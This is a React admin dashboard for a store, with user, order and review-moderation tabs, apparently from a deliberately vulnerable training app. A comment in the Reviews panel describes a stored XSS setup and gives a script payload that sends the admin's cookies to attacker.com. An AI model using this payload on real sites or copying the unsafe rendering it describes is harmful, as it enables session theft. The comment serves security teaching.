import { useState, useEffect } from 'react';
import axios from 'axios';

const TABS = ['Overview', 'Users', 'Orders', 'Reviews'];

export default function AdminDashboard() {
  const [tab, setTab] = useState('Overview');
  const [stats, setStats] = useState(null);
  const [users, setUsers] = useState([]);
  const [orders, setOrders] = useState([]);
  const [reviews, setReviews] = useState([]);
  const [loading, setLoading] = useState(false);

  useEffect(() => {
    axios.get('/api/admin/stats').then(res => setStats(res.data)).catch(() => {});
  }, []);

  useEffect(() => {
    setLoading(true);
    if (tab === 'Users') {
      axios.get('/api/admin/users').then(res => setUsers(res.data.users || [])).catch(() => {}).finally(() => setLoading(false));
    } else if (tab === 'Orders') {
      axios.get('/api/admin/orders').then(res => setOrders(res.data.orders || [])).catch(() => {}).finally(() => setLoading(false));
    } else if (tab === 'Reviews') {
      axios.get('/api/admin/reviews').then(res => setReviews(res.data.reviews || [])).catch(() => {}).finally(() => setLoading(false));
    } else {
      setLoading(false);
    }
  }, [tab]);

  const approveReview = async (id) => {
    await axios.put(`/api/admin/reviews/${id}/approve`);
    setReviews(r => r.map(rv => rv.id === id ? { ...rv, is_approved: 1 } : rv));
  };

  const deleteReview = async (id) => {
    await axios.delete(`/api/admin/reviews/${id}`);
    setReviews(r => r.filter(rv => rv.id !== id));
  };

  return (
    <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8 page-enter">
      <div className="flex items-center justify-between mb-8">
        <div>
          <h1 className="font-display text-2xl font-bold text-gray-900">Admin Dashboard</h1>
          <p className="text-gray-500 text-sm mt-1">Manage your store</p>
        </div>
        <span className="badge bg-red-100 text-red-700 text-xs">Admin Access</span>
      </div>

      {/* Stats */}
      {stats && (
        <div className="grid grid-cols-2 md:grid-cols-3 lg:grid-cols-6 gap-4 mb-8">
          {[
            { label: 'Users', value: stats.users, icon: '👥' },
            { label: 'Orders', value: stats.orders, icon: '📦' },
            { label: 'Products', value: stats.products, icon: '🛍️' },
            { label: 'Revenue', value: `$${stats.revenue?.toFixed(0)}`, icon: '💰' },
            { label: 'Pending', value: stats.pending_orders, icon: '⏳' },
            { label: 'Reviews', value: stats.pending_reviews, icon: '⭐' },
          ].map(s => (
            <div key={s.label} className="card p-4 text-center">
              <p className="text-2xl mb-1">{s.icon}</p>
              <p className="font-bold text-xl text-gray-900">{s.value}</p>
              <p className="text-xs text-gray-500">{s.label}</p>
            </div>
          ))}
        </div>
      )}

      {/* Tabs */}
      <div className="border-b border-gray-200 mb-6">
        <nav className="flex gap-6">
          {TABS.map(t => (
            <button key={t} onClick={() => setTab(t)}
              className={`pb-3 text-sm font-medium border-b-2 transition-colors ${
                tab === t ? 'border-indigo-600 text-indigo-600' : 'border-transparent text-gray-500 hover:text-gray-700'
              }`}>
              {t}
            </button>
          ))}
        </nav>
      </div>

      {loading ? (
        <div className="space-y-3">
          {[1,2,3,4,5].map(i => <div key={i} className="h-12 bg-gray-100 rounded-lg animate-pulse" />)}
        </div>
      ) : (
        <>
          {/* Overview */}
          {tab === 'Overview' && (
            <div className="grid md:grid-cols-2 gap-6">
              <div className="card p-5">
                <h3 className="font-semibold text-gray-900 mb-3">Quick Actions</h3>
                <div className="space-y-2">
                  <button onClick={() => setTab('Reviews')} className="w-full text-left p-3 bg-amber-50 hover:bg-amber-100 rounded-lg text-sm text-amber-800 transition-colors">
                    ⭐ {stats?.pending_reviews} reviews pending moderation
                  </button>
                  <button onClick={() => setTab('Orders')} className="w-full text-left p-3 bg-blue-50 hover:bg-blue-100 rounded-lg text-sm text-blue-800 transition-colors">
                    📦 {stats?.pending_orders} orders pending
                  </button>
                </div>
              </div>
              <div className="card p-5">
                <h3 className="font-semibold text-gray-900 mb-3">System Info</h3>
                <div className="space-y-2 text-sm text-gray-600">
                  <p>🟢 API Status: Online</p>
                  <p>🗄️ Database: SQLite v3.41</p>
                  <p>🔐 JWT Auth: Active</p>
                  <p className="text-xs text-gray-400 mt-2">v2.1.4 · Node.js</p>
                </div>
              </div>
            </div>
          )}

          {/* Users */}
          {tab === 'Users' && (
            <div className="card overflow-hidden">
              <table className="w-full text-sm">
                <thead className="bg-gray-50 border-b border-gray-200">
                  <tr>
                    {['ID', 'Name', 'Email', 'Role', 'Phone', 'Joined', 'Status'].map(h => (
                      <th key={h} className="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase tracking-wider">{h}</th>
                    ))}
                  </tr>
                </thead>
                <tbody className="divide-y divide-gray-100">
                  {users.map(u => (
                    <tr key={u.id} className="hover:bg-gray-50">
                      <td className="px-4 py-3 text-gray-400 font-mono text-xs">{u.id}</td>
                      <td className="px-4 py-3 font-medium text-gray-900">{u.name}</td>
                      <td className="px-4 py-3 text-gray-600">{u.email}</td>
                      <td className="px-4 py-3">
                        <span className={`badge ${u.role === 'admin' ? 'bg-red-100 text-red-700' : 'bg-gray-100 text-gray-700'}`}>{u.role}</span>
                      </td>
                      <td className="px-4 py-3 text-gray-500">{u.phone || '—'}</td>
                      <td className="px-4 py-3 text-gray-500">{new Date(u.created_at).toLocaleDateString()}</td>
                      <td className="px-4 py-3">
                        <span className={`badge ${u.is_active ? 'bg-green-100 text-green-700' : 'bg-gray-100 text-gray-500'}`}>
                          {u.is_active ? 'Active' : 'Inactive'}
                        </span>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          )}

          {/* Orders */}
          {tab === 'Orders' && (
            <div className="card overflow-hidden">
              <table className="w-full text-sm">
                <thead className="bg-gray-50 border-b border-gray-200">
                  <tr>
                    {['Order #', 'Customer', 'Email', 'Total', 'Status', 'Payment', 'Date'].map(h => (
                      <th key={h} className="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase tracking-wider">{h}</th>
                    ))}
                  </tr>
                </thead>
                <tbody className="divide-y divide-gray-100">
                  {orders.map(o => (
                    <tr key={o.id} className="hover:bg-gray-50">
                      <td className="px-4 py-3 font-mono font-medium text-indigo-600">#{o.id}</td>
                      <td className="px-4 py-3 font-medium text-gray-900">{o.customer_name}</td>
                      <td className="px-4 py-3 text-gray-500">{o.customer_email}</td>
                      <td className="px-4 py-3 font-semibold text-gray-900">${o.total?.toFixed(2)}</td>
                      <td className="px-4 py-3">
                        <span className={`badge text-xs ${
                          o.status === 'delivered' ? 'bg-green-100 text-green-700' :
                          o.status === 'shipped' ? 'bg-blue-100 text-blue-700' :
                          o.status === 'cancelled' ? 'bg-red-100 text-red-700' :
                          'bg-yellow-100 text-yellow-700'
                        }`}>{o.status}</span>
                      </td>
                      <td className="px-4 py-3 text-gray-500">{o.payment_status}</td>
                      <td className="px-4 py-3 text-gray-400">{new Date(o.created_at).toLocaleDateString()}</td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          )}

          {/* Reviews - Stored XSS demo panel */}
          {tab === 'Reviews' && (
            <div className="space-y-4">
              <div className="bg-amber-50 border border-amber-200 rounded-lg p-3 text-xs text-amber-800">
                ⚠️ Review moderation panel — approve or reject user-submitted reviews before they go public.
              </div>
              {reviews.length === 0 && (
                <p className="text-gray-400 text-sm text-center py-8">No reviews pending.</p>
              )}
              {reviews.map(r => (
                <div key={r.id} className={`card p-5 ${!r.is_approved ? 'border-amber-200' : ''}`}>
                  <div className="flex items-start justify-between mb-3">
                    <div>
                      <p className="font-semibold text-gray-900 text-sm">{r.user_name} <span className="text-gray-400 font-normal">({r.user_email})</span></p>
                      <p className="text-xs text-gray-400">{r.product_name} · {new Date(r.created_at).toLocaleDateString()}</p>
                    </div>
                    <div className="flex items-center gap-2">
                      <span className={`badge ${r.is_approved ? 'bg-green-100 text-green-700' : 'bg-amber-100 text-amber-700'}`}>
                        {r.is_approved ? 'Approved' : 'Pending'}
                      </span>
                    </div>
                  </div>

                  {r.title && <p className="font-medium text-gray-900 text-sm mb-1">{r.title}</p>}

                  {/*
                    STORED XSS DEMO:
                    In a real vulnerable admin panel, the review comment would be rendered
                    with dangerouslySetInnerHTML, executing any stored script payloads.
                    Example: dangerouslySetInnerHTML={{ __html: r.comment }}
                    
                    The API endpoint /api/admin/reviews returns the raw unsanitized comment.
                    An attacker posts: <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
                    When an admin views this panel, the script executes in their browser.
                    
                    For this demo, we show the raw content so you can see the payload.
                    In Burp Suite, intercept the GET /api/admin/reviews response to see the raw XSS payload.
                  */}
                  <div className="bg-gray-50 rounded p-2 text-sm text-gray-700 font-mono text-xs break-all">
                    {r.comment}
                  </div>

                  <div className="flex gap-2 mt-3">
                    {!r.is_approved && (
                      <button onClick={() => approveReview(r.id)}
                        className="text-xs bg-green-600 text-white px-3 py-1.5 rounded-lg hover:bg-green-700 transition-colors">
                        ✓ Approve
                      </button>
                    )}
                    <button onClick={() => deleteReview(r.id)}
                      className="text-xs bg-red-100 text-red-700 px-3 py-1.5 rounded-lg hover:bg-red-200 transition-colors">
                      Delete
                    </button>
                  </div>
                </div>
              ))}
            </div>
          )}
        </>
      )}
    </div>
  );
}
